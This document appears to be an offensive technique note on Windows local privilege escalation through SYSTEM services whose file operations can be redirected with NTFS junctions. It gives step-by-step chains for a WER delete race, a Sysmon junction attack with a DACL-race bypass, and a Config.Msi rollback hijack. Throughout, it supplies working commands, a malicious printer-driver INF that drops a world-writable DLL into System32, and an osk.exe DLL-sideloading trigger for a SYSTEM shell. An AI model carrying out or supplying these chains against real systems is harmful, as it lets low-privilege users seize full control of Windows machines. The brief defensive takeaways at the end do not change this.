# Windows Privileged Service File Operation LPE

SYSTEM services performing file ops (write/delete/move) in user-accessible dirs without impersonation → replace target dir w/ NTFS junction → SYSTEM follows redirect → arb file write/delete/move → chain to SYSTEM code exec via Config.Msi rollback, printer driver INF, DLL hijacking, or service binary replacement.

## Indicators

```powershell
# Procmon: SYSTEM user, CreateFile/DeleteFile ops, path starts C:\ProgramData/Windows\Temp/C:\Users
Get-Service | Where-Object { $_.Status -eq 'Running' } | Select-Object Name, DisplayName
Test-Path "C:\Config.Msi"
Get-ItemProperty "HKLM:\SOFTWARE\Microsoft\Windows\CurrentVersion\Installer\Folders" -Name "C:\Config.Msi\" -ErrorAction SilentlyContinue
icacls "C:\Sysmon"
mklink /J C:\test_junction C:\Windows\System32  # test: confirms dir replaceable by low-priv user
```

---

## Variant 1: WER Arbitrary File Delete via Symlink Race

`CWerService::SvcCollectETWLogs`: creates `.buf.etl` in `%UserProfile%\AppData\Local\Temp\{GUID}\` → `MoveFileW` → if fails → `DeleteFileW` runs as SYSTEM w/o impersonation.

```c
// Vulnerable WerSvc logic
hFile = CreateFileW(fileName, ...);         // Creates .buf.etl as SYSTEM
if (!MoveFileW(fileName, newFileName)) {    // Attacker forces failure
    DeleteFileW(fileName);                  // SYSTEM deletes attacker-redirected path
}
```

ETW session registry keys (control predicted filename):
```
HKLM\Software\Microsoft\Windows\Windows Error Reporting\EtwSessions
HKLM\Software\Microsoft\Windows\Windows Error Reporting\DynamicEtwSessions
```

**Steps:**
1. Monitor `%LOCALAPPDATA%\Temp` for `{GUID}` subdir creation:
```powershell
$watcher = New-Object System.IO.FileSystemWatcher "%LOCALAPPDATA%\Temp", "*"
$watcher.NotifyFilter = [System.IO.NotifyFilters]::DirectoryName
$watcher.EnableRaisingEvents = $true
Register-ObjectEvent $watcher Created -Action { Write-Host "Created: $($Event.SourceEventArgs.FullPath)" }
```
2. Trigger WER: `powershell -Command "[Environment]::FailFast('Error')"`
3. Delete `.buf.etl` immediately after appears → forces `MoveFileW` failure
4. Convert `{GUID}` dir to mount point → `\RPC Control`
5. Create object manager symlink: `\RPC Control\<session>.buf.etl` → `\??\C:\Windows\System32\<target>`
6. SYSTEM `DeleteFileW` follows mount point → object symlink → deletes target

Note: hardlink mitigations on Windows 10 20H1+ require mount point + `\RPC Control` symlink chain. Standard users can create object manager symlinks in `\RPC Control` w/o elevation.

---

## Variant 2: Sysmon ClipboardChange RPC — Arb Write + Delete via Junction

Sysmon ClipboardChange RPC reachable by any local user → SYSTEM writes clipboard content to `C:\Sysmon\<filename>` → deletes it. If `C:\Sysmon` not pre-created w/ secure perms → attacker pre-creates as junction.

**Affected:** Sysmon 12.0–14.12 (fixed 14.13). Prereq: ClipboardChange NOT in Sysmon config.

**Direct junction attack (Sysmon < 14.11):**
```cmd
mklink /J C:\Sysmon C:\Windows\System32\DriverStore\FileRepository\<printer-driver-dir>
REM Trigger ClipboardChange RPC → SYSTEM write/delete redirected through junction → deletes target .INF
```

**Patch bypass via DACL race (Sysmon 14.11–14.12):**
```
1. Let Sysmon CreateDirectory C:\Sysmon (don't pre-create)
2. Open handle to C:\Sysmon immediately after CreateDirectory (before SetFileSecurity)
3. Change DACL via open handle → grant low-priv user write access
4. Proceed w/ junction exploitation
```

**Full chain — arb delete → SYSTEM shell via printer driver:**
```powershell
# Step 1: Arb delete — junction C:\Sysmon → printer driver INF dir
mklink /J C:\Sysmon "C:\Windows\System32\DriverStore\FileRepository\<printer-driver-dir>"
# Trigger RPC → deletes target .INF

# Step 2: Arb write — re-point junction, trigger RPC w/ crafted clipboard → write modified .INF

# Step 3: Modified INF copies attacker DLL to C:\Windows\System32 w/ world-writable perms
```

Malicious printer driver INF:
```ini
[DestinationDirs]
DefaultDestDir = 11  ; %windir%\System32

[PrinterDriver.CopyFiles]
payload.dll

[PrinterDriver.Security]
"D:(A;;GA;;;WD)"  ; Grant Everyone full access to copied DLL

[DefaultInstall]
CopyFiles = MyFiles
[MyFiles]
evil.dll
[SourceDisksFiles]
evil.dll = 1
[SourceDisksNames]
1 = %SystemDrive%\evil_source
```

```powershell
Get-Printer | Select-Object Name, DriverName
rundll32 printui.dll,PrintUIEntry /ia /m "<DriverName>" /f "<path-to-modified-INF>"
```

**Techniques summary:**

| Technique | Description |
|---|---|
| RPC-triggered SYSTEM file ops | Low-priv sends data via RPC → SYSTEM writes/deletes |
| Directory junction attack | `C:\Sysmon` junction redirects SYSTEM I/O |
| DACL race condition | Open handle before `SetFileSecurity` applies restrictive ACL |
| INF CopyFiles abuse | Setup INF can copy files, create services, modify registry |
| Printer driver reinstall | Low-priv users reinstall drivers via Print Spooler w/o elevation |
| MSI repair LPE | Arb delete → trigger MSI repair → SYSTEM-level file restore race |

---

## Variant 3: General Pattern — Testing Methodology

```powershell
# 1. Identify candidates: Procmon SYSTEM user, CreateFile/DeleteFile, user-accessible paths
icacls "C:\<ServiceDirectory>"
Get-Acl "C:\<ServiceDirectory>"

# 2. Test junction creation
mklink /J "C:\<ServiceDirectory>" "C:\Windows\System32"  # success = replaceable by low-priv

# 3. Trigger file op (RPC call, event, config change) → verify redirection followed junction
Get-Item "C:\Windows\System32\<filename_written_by_service>"
```

Primitives reference:

| Primitive | Abuse Pattern |
|---|---|
| Arb file delete | Delete `.INF` → force driver reinstall → supply malicious INF w/ DLL copy directive |
| Arb file delete | Delete `C:\Config.Msi::$INDEX_ALLOCATION` → enables Config.Msi rollback hijack |
| Arb file write | Write DLL to System32 via junction → trigger sideloading by privileged process |
| DACL race | Open handle before `SetFileSecurity` → maintain access after lockdown |

---

## Variant 4: Config.Msi Rollback Hijack — Arb Delete → SYSTEM Code Execution

Windows Installer stores rollback data in `C:\Config.Msi` (`.rbs` changes, `.rbf` backups). Registry value marks folder trusted. Delete `C:\Config.Msi` + recreate w/ weak DACLs → installer still trusts → plant fraudulent `.rbs`/`.rbf` → SYSTEM drops attacker DLL during rollback.

**Primary escalation chain from any SYSTEM-level arb file/folder delete primitive.**

**Stage 1: Force `C:\Config.Msi` to persist:**
```
1. Install custom .msi (UAC compliant, custom actions w/ named sync events)
2. Initiate uninstall → installer moves file to C:\Config.Msi as .rbf backup
3. Hold handle to .rbf WITHOUT FILE_SHARE_DELETE (prevents deletion)
4. Uninstall completes but can't delete .rbf or C:\Config.Msi
5. Registry value persists → installer still considers folder trusted
6. Delete .rbf manually → C:\Config.Msi = empty trusted folder
```

**Between stages: trigger arb folder delete on `C:\Config.Msi`** via one of:
- Direct arb folder delete
- Arb file delete: pass `C:\Config.Msi::$INDEX_ALLOCATION` (NTFS ADS trick: deletes folder via `DeleteFileW`)
- Folder contents delete: junction + oplock chain

**Oplock chain for folder contents delete → folder delete:**
```
1. Create temp\folder1\file1.txt; set oplock on file1.txt
2. Wait for SYSTEM to enumerate + try to delete file1.txt → oplock fires
3. In oplock callback:
   a. Move file1.txt elsewhere (clears oplock target)
   b. Convert temp\folder1 to junction → \RPC Control
   c. Create symlink: \RPC Control\file1.txt → C:\Config.Msi::$INDEX_ALLOCATION
4. Release oplock → SYSTEM deletes via chain → C:\Config.Msi deleted
```

**Stage 2: Hijack rollback:**
```
1. Recreate C:\Config.Msi w/ weak DACLs, hold WRITE_DAC handle
2. Install .msi again w/ ERROROUT variable set
3. Installer writes .rbs → reapply weak DACL via saved WRITE_DAC handle
4. Replace .rbs w/ fraudulent version; drop fraudulent .rbf w/ attacker DLL
5. Custom action triggers intentional install error → rollback begins
6. Installer reads fraudulent .rbs/.rbf → drops attacker DLL as SYSTEM
7. Trigger DLL load via On-Screen Keyboard (osk.exe loads HID.DLL via sideloading)
   → Ctrl+Alt+Delete → SYSTEM shell
```

```cmd
REM Chained exploitation flow
REM FolderOrFileDeleteToSystem.exe  -- waits for C:\Config.Msi deletion
REM FolderContentsDeleteToFolderDelete.exe /target C:\Config.Msi
del /q C:\test1\*  REM triggers privileged folder contents delete
REM Stage 2: FolderOrFileDeleteToSystem drops HID.DLL
REM osk.exe → Ctrl+Alt+Delete → SYSTEM shell
```

```powershell
# Recon
schtasks /query /fo LIST /v | findstr /i "SYSTEM"
[System.Environment]::OSVersion
Test-Path "C:\Config.Msi"
```

Notes:
- Generic — works w/ ANY arb file/folder delete/move/rename primitive running as SYSTEM
- Two-stage variant eliminates race conditions
- `::$INDEX_ALLOCATION` converts file delete to folder delete on NTFS
- `WRITE_DAC` handle persists across DACL changes → allows reapplication of weak DACLs
- Primitive power: folder delete/move/rename > file delete > folder contents delete > folder create (DoS only)
- No generic fix; individual vulns patched case-by-case, but underlying Installer rollback mechanism remains

---

## Validation

```cmd
REM Non-destructive test target:
dir C:\Windows\System32\license.rtf
REM File not found → arb delete as SYSTEM confirmed (easily restorable)

REM Confirm DLL drop via rollback:
Get-ChildItem C:\Windows\System32\ | Where-Object Name -eq 'HID.DLL'
REM osk.exe → Process Monitor: LoadImage osk.exe path=HID.DLL
REM Ctrl+Alt+Delete → verify NT AUTHORITY\SYSTEM
```

---

## Key Takeaways

- Privileged file ops in user-writable paths = arb file operation via junction/symlink redirection
- Impersonation must be applied in cleanup/fallback paths too; `DeleteFileW` after failed `MoveFileW` running as service token = exploitable
- Mount point + object manager symlink = modern primitive (replaces hardlinks blocked by Windows 10 20H1+ mitigations)
- TOCTOU in error-handling code (failed-op fallback) frequently missed in code review
- Arb delete → Config.Msi rollback hijack = reliable SYSTEM code exec w/o race conditions
- DACL race between dir creation + permission application exploitable via handle-hold
- Standard users can reinstall printer drivers via Print Spooler by default → persistent INF-based DLL injection into privileged processes
